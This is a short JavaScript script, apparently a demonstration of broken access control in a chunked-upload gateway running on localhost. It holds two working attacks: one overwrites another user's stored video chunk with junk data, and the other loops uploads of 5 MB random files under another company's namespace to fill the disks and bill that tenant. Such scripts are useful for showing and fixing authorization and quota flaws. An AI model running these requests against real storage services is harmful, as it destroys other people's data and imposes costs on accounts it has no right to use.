import crypto from 'node:crypto';

const GATEWAY = 'http://localhost:3000';
const sha256 = (buf) => crypto.createHash('sha256').update(buf).digest('hex');

// Attack 1: overwrite Aman's real video with junk
const fakeData = Buffer.from('this is not a lecture');
let res = await fetch(`${GATEWAY}/upload/aman-app/vid_1/chunk_1`, {
  method: 'PUT',
  body: fakeData,
  headers: { 'X-Checksum-SHA256': sha256(fakeData) },
});
console.log("Overwrite Aman's chunk_1:", res.status);

// Attack 2: fill the disks, billed to someone else's account
for (let i = 1; i <= 5; i++) {
  const junk = crypto.randomBytes(5 * 1024 * 1024);
  res = await fetch(`${GATEWAY}/upload/some-other-company/junk/file_${i}`, {
    method: 'PUT',
    body: junk,
    headers: { 'X-Checksum-SHA256': sha256(junk) },
  });
  console.log(`Junk file ${i}:`, res.status);
}




